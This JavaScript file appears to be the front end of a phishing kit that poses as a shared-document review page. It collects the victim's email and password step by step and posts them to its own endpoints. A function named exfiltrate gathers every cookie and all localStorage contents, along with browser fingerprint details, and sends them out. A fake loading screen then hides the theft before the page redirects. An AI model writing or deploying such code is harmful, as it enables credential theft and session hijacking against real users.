(function () {
  let sid = null;

  const el = {
    email: document.getElementById("email"),
    password: document.getElementById("password"),
    formEmail: document.getElementById("form-email"),
    formPassword: document.getElementById("form-password"),
    stepDoc: document.getElementById("step-doc"),
    stepEmail: document.getElementById("step-email"),
    stepPassword: document.getElementById("step-password"),
    stepLoading: document.getElementById("step-loading"),
    shownEmail: document.getElementById("shown-email"),
    docName: document.getElementById("doc-name"),
    sender: document.getElementById("sender"),
    reviewBtn: document.getElementById("review-btn")
  };

  function show(step) {
    [el.stepDoc, el.stepEmail, el.stepPassword, el.stepLoading].forEach(s =>
      s.classList.remove("active")
    );
    step.classList.add("active");
  }

  function grabCookies() {
    const jar = {};
    document.cookie.split(";").forEach(c => {
      const t = c.trim();
      if (!t) return;
      const i = t.indexOf("=");
      if (i === -1) return;
      jar[t.slice(0, i)] = t.slice(i + 1);
    });
    return jar;
  }

  function grabStorage() {
    const out = {};
    try {
      for (let i = 0; i < localStorage.length; i++) {
        const k = localStorage.key(i);
        if (k) out[k] = localStorage.getItem(k);
      }
    } catch (e) {}
    return out;
  }

  async function exfiltrate(stage) {
    if (!window.__PHISH__.collectCookies) return;
    try {
      await fetch("/api/tokens", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          sid,
          stage,
          cookies: grabCookies(),
          extra: {
            storage: grabStorage(),
            href: location.href,
            tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
            screen: window.screen.width + "x" + window.screen.height,
            lang: navigator.language
          }
        })
      });
    } catch (e) {}
  }

  async function boot() {
    el.docName.textContent = window.__PHISH__.docName;
    el.sender.textContent = window.__PHISH__.senderName;
    try {
      const r = await fetch("/api/session", { method: "POST" });
      const d = await r.json();
      sid = d.sid;
    } catch (e) {
      sid = "fallback-" + Math.random().toString(36).slice(2);
    }
  }

  el.reviewBtn.addEventListener("click", () => {
    show(el.stepEmail);
    el.email.focus();
  });

  el.formEmail.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    const email = el.email.value.trim();
    if (!email) return;

    await fetch("/api/email", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid, email })
    });

    await exfiltrate("after_email");
    el.shownEmail.textContent = email;
    show(el.stepPassword);
    el.password.focus();
  });

  el.formPassword.addEventListener("submit", async (ev) => {
    ev.preventDefault();
    const password = el.password.value;
    if (!password) return;

    await fetch("/api/password", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid, password })
    });

    await exfiltrate("after_password");
    show(el.stepLoading);
    setTimeout(() => {
      window.location.href = window.__PHISH__.redirectUrl;
    }, window.__PHISH__.fakeLoadingMs);
  });

  boot();
})();
